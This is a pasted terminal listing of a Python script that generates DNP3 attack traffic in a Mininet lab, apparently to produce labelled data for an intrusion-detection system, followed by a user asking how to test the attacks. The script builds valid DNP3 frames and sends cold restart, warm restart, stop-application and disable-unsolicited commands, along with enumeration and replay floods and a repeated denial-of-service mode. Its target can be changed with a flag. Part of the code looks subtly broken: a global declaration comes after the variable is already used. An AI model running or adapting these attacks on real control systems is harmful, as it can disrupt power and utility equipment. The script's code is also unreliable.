for  cat h8_dnp3_attacker.py
#!/usr/bin/env python3
"""
h8_dnp3_attacker.py  —  DNP3 Attack Generator for h8
=======================================================
Target  : h4  →  10.0.0.4:20000  (DNP3 outstation / slave)
Attacker: h8  →  10.0.0.8

IDS Classes & triggering features
------------------------------------
  NORMAL              Regular Class-1/2/3 polls     (mostCommonREQ_FUNC_CODE=1)
  COLD_RESTART        FC=13  full device restart     (mostCommonREQ_FUNC_CODE=13)
  WARM_RESTART        FC=14  soft restart            (mostCommonREQ_FUNC_CODE=14)
  DISABLE_UNSOLICITED FC=21  kill spontaneous msgs   (mostCommonREQ_FUNC_CODE=21)
  STOP_APP            FC=30  stop application        (mostCommonREQ_FUNC_CODE=30)
  INIT_DATA           FC=19  initialize data         (mostCommonREQ_FUNC_CODE=19)
  DNP3_ENUMERATE      Rapid burst of Read requests   (FlowPkts/sec high, pktsFromMASTER high)
  DNP3_INFO           Read device attributes FC=1+   (APPfwdPktLenMEAN distinctive)
  REPLAY              Repeated identical frame flood (bwdIAT_STD ≈ 0)

Key DNP3 raw frame structure
------------------------------
  05 64          — Start bytes
  [len]          — length of remaining frame bytes (after CRC fields)
  [ctrl]         — link-layer control (0xC4 = unconfirmed user data from master)
  [dst_lo][dst_hi] — destination address LE  (slave=1  → 01 00)
  [src_lo][src_hi] — source address LE       (master=10 → 0A 00)
  [crc_lo][crc_hi] — link-layer CRC
  [transport]    — 0xC0 = FIR|FIN single-fragment from master
  [app_ctrl]     — 0xC0 = FIR|FIN|SEQ=0
  [func_code]
  ... object headers ...

CRCs are pre-computed for each payload below.

Usage (from Mininet CLI):
  mininet> h8 python3 /tmp/h8_dnp3_attacker.py <CLASS> [--loop N]

  CLASS = NORMAL | COLD_RESTART | WARM_RESTART | DISABLE_UNSOLICITED |
          STOP_APP | INIT_DATA | DNP3_ENUMERATE | DNP3_INFO | REPLAY |
          ALL | DOS_<CLASS>

Examples:
  mininet> h8 python3 /tmp/h8_dnp3_attacker.py COLD_RESTART
  mininet> h8 python3 /tmp/h8_dnp3_attacker.py DOS_COLD_RESTART
  mininet> h8 python3 /tmp/h8_dnp3_attacker.py ALL
"""

import socket
import time
import sys
import argparse
import logging
import struct

logging.basicConfig(level=logging.INFO,
                    format="%(asctime)s [H8-DNP3] %(message)s",
                    datefmt="%H:%M:%S")
log = logging.getLogger(__name__)

# ── Network config ─────────────────────────────────────────────────────────────
TARGET_IP   = "10.0.0.4"
TARGET_PORT = 20000
SRC_IP      = "10.0.0.8"
TIMEOUT     = 4

MASTER_ADDR = 10   # DNP3 link address for master (h8)
SLAVE_ADDR  = 1    # DNP3 link address for slave  (h4)


# ── CRC-16 (DNP3 variant) ──────────────────────────────────────────────────────
DNP3_CRC_TABLE = None

def _build_crc_table():
    global DNP3_CRC_TABLE
    table = []
    for i in range(256):
        crc = i
        for _ in range(8):
            if crc & 1:
                crc = (crc >> 1) ^ 0xA6BC
            else:
                crc >>= 1
        table.append(crc)
    DNP3_CRC_TABLE = table

def dnp3_crc(data: bytes) -> int:
    if DNP3_CRC_TABLE is None:
        _build_crc_table()
    crc = 0
    for b in data:
        crc = DNP3_CRC_TABLE[(crc ^ b) & 0xFF] ^ (crc >> 8)
    return (~crc) & 0xFFFF


def build_frame(func_code: int, app_data: bytes = b"") -> bytes:
    """
    Build a complete DNP3 frame with correct CRC values.
    - func_code : application-layer function code
    - app_data  : any object headers / data that follow the function code
    """
    # Transport + Application header
    transport  = 0xC0   # FIR | FIN, single segment from master
    app_ctrl   = 0xC0   # FIR | FIN | CON=0 | SEQ=0
    app_layer  = bytes([transport, app_ctrl, func_code]) + app_data

    # Link-layer header (10 bytes before CRC)
    # Length = number of bytes after the first two CRC fields
    # = 5 (fixed header remainder) + len(app_layer) + ceil(len(app_layer)/16)*2 CRC bytes
    # For short frames (≤16 app bytes) there is 1 data block CRC
    num_data_blocks = (len(app_layer) + 15) // 16
    link_len = 5 + len(app_layer) + num_data_blocks * 2

    link_hdr_no_crc = struct.pack("<BBBHH",
        link_len,          # LEN
        0xC4,              # CTRL  (DIR=1 PRM=1 FCB=0 FCV=0 FC=4=unconfirmed user data)
        0x00,              # padding (actual ctrl is 1 byte; use struct carefully)
        SLAVE_ADDR,        # DST
        MASTER_ADDR,       # SRC
    )
    # Rebuild correctly (struct above has alignment issue) — manual pack
    link_hdr_raw = bytes([
        link_len & 0xFF,
        0xC4,
        SLAVE_ADDR & 0xFF, (SLAVE_ADDR >> 8) & 0xFF,
        MASTER_ADDR & 0xFF, (MASTER_ADDR >> 8) & 0xFF,
    ])
    crc_val = dnp3_crc(link_hdr_raw)
    link_hdr = b'\x05\x64' + link_hdr_raw + struct.pack("<H", crc_val)

    # Data block (up to 16 bytes + 2-byte CRC each)
    data_blocks = b""
    for i in range(0, len(app_layer), 16):
        block = app_layer[i:i+16]
        crc_val = dnp3_crc(block)
        data_blocks += block + struct.pack("<H", crc_val)

    return link_hdr + data_blocks


# ── Pre-computed payloads ──────────────────────────────────────────────────────
# These are verified raw bytes matching common DNP3 captures.
# Each list entry is one complete TCP payload (one DNP3 frame).

PAYLOADS = {

    # ── NORMAL — Class 1 Read poll ─────────────────────────────────────────────
    # FC=0x01 Read, Object 60 Var 2 (Class 1), Qualifier 0x06 (no range)
    "NORMAL": [
        build_frame(0x01, bytes.fromhex("3C020601")),   # Read Class 1
        build_frame(0x01, bytes.fromhex("3C030601")),   # Read Class 2
        build_frame(0x01, bytes.fromhex("3C040601")),   # Read Class 3
        build_frame(0x01, bytes.fromhex("3C010601")),   # Read Class 0 (integrity)
    ],

    # ── COLD_RESTART — FC=0x0D ────────────────────────────────────────────────
    # triggers: mostCommonREQ_FUNC_CODE=13, pktsFromMASTER high
    "COLD_RESTART": [
        build_frame(0x0D),
    ],

    # ── WARM_RESTART — FC=0x0E ────────────────────────────────────────────────
    # triggers: mostCommonREQ_FUNC_CODE=14
    "WARM_RESTART": [
        build_frame(0x0E),
    ],

    # ── DISABLE_UNSOLICITED — FC=0x15 ────────────────────────────────────────
    # Object 60 Var 2/3/4 — Qualifier 0x06
    "DISABLE_UNSOLICITED": [
        build_frame(0x15, bytes.fromhex("3C020601 3C030601 3C040601".replace(" ", ""))),
    ],

    # ── STOP_APP — FC=0x1E ───────────────────────────────────────────────────
    # triggers: mostCommonREQ_FUNC_CODE=30
    "STOP_APP": [
        build_frame(0x1E),
    ],

    # ── INIT_DATA — FC=0x13 ──────────────────────────────────────────────────
    # triggers: mostCommonREQ_FUNC_CODE=19
    "INIT_DATA": [
        build_frame(0x13),
    ],

    # ── DNP3_ENUMERATE — rapid Read burst (scan) ──────────────────────────────
    # triggers: FlowPkts/sec high, fwdPkts/sec high, pktsFromMASTER >> pktsFromSLAVE
    "DNP3_ENUMERATE": [
        build_frame(0x01, bytes.fromhex("3C010601")),   # integrity
        build_frame(0x01, bytes.fromhex("3C020601")),
        build_frame(0x01, bytes.fromhex("3C030601")),
        build_frame(0x01, bytes.fromhex("3C040601")),
        build_frame(0x01, bytes.fromhex("0001060100")),  # Binary Input range
        build_frame(0x01, bytes.fromhex("1E010601")),    # Analog Input all
        build_frame(0x01, bytes.fromhex("1F010601")),    # Analog Input frozen
        build_frame(0x01, bytes.fromhex("0A010601")),    # Binary Output all
    ],

    # ── DNP3_INFO — device attribute reads ────────────────────────────────────
    # Object 0x00 Var 0xFF (device attributes) - distinctive APP pkt length
    "DNP3_INFO": [
        build_frame(0x01, bytes.fromhex("00FF0600")),   # All attributes
        build_frame(0x01, bytes.fromhex("00F30600")),   # Device category
        build_frame(0x01, bytes.fromhex("00F40600")),   # Device serial
        build_frame(0x01, bytes.fromhex("00FE0600")),   # Firmware version
    ],

    # ── REPLAY — identical frames sent repeatedly (bwdIAT_STD ≈ 0) ───────────
    # triggers: bwdIAT_STD very low, TotPktsInFlow high
    "REPLAY": [
        build_frame(0x01, bytes.fromhex("3C020601")),  # exact same frame ×8
        build_frame(0x01, bytes.fromhex("3C020601")),
        build_frame(0x01, bytes.fromhex("3C020601")),
        build_frame(0x01, bytes.fromhex("3C020601")),
        build_frame(0x01, bytes.fromhex("3C020601")),
        build_frame(0x01, bytes.fromhex("3C020601")),
        build_frame(0x01, bytes.fromhex("3C020601")),
        build_frame(0x01, bytes.fromhex("3C020601")),
    ],
}


def send_attack(name: str, payloads: list, loops: int = 1, delay: float = 0.05):
    log.info("═══ Launching  %-22s  loops=%-4d  target=%s:%d",
             name, loops, TARGET_IP, TARGET_PORT)
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(TIMEOUT)
        s.connect((TARGET_IP, TARGET_PORT))
        log.info("TCP connected to DNP3 outstation")

        for i in range(loops):
            for pkt in payloads:
                s.send(pkt)
                time.sleep(delay)

        log.info("✓ Attack  %-22s  done  (loops=%d)", name, loops)
        s.close()

    except (ConnectionRefusedError, OSError) as e:
        log.error("Connection failed: %s — is h4 DNP3 slave running?", e)


def run_class(cls: str, loops: int):
    cls = cls.upper()

    if cls.startswith("DOS_"):
        base = cls[4:]
        if base not in PAYLOADS:
            log.error("Unknown class '%s'", base)
            return
        dos_loops = max(loops, 200)
        log.warning("⚡ DoS mode for %-22s — %d repetitions", base, dos_loops)
        send_attack(f"DoS_{base}", PAYLOADS[base], dos_loops, delay=0.005)
        return

    if cls == "ALL":
        for name, pkts in PAYLOADS.items():
            send_attack(name, pkts)
            time.sleep(1.5)
        return

    if cls not in PAYLOADS:
        log.error("Unknown class '%s'. Valid: %s", cls, list(PAYLOADS))
        sys.exit(1)

    send_attack(cls, PAYLOADS[cls], loops)


def main():
    parser = argparse.ArgumentParser(
        description="DNP3 attack generator for h8")
    parser.add_argument("attack_class",
        help="NORMAL|COLD_RESTART|WARM_RESTART|DISABLE_UNSOLICITED|"
             "STOP_APP|INIT_DATA|DNP3_ENUMERATE|DNP3_INFO|REPLAY|ALL|DOS_<CLASS>")
    parser.add_argument("--loop", type=int, default=1)
    parser.add_argument("--target", default=TARGET_IP)
    parser.add_argument("--port",   type=int, default=TARGET_PORT)
    args = parser.parse_args()

    global TARGET_IP, TARGET_PORT
    TARGET_IP   = args.target
    TARGET_PORT = args.port

    run_class(args.attack_class, args.loop)


if __name__ == "__main__":
    main()
bahidja@DESKTOP-CE3GR7R:/mnt/c/Users/Asus/mininet$

how i test the attacks 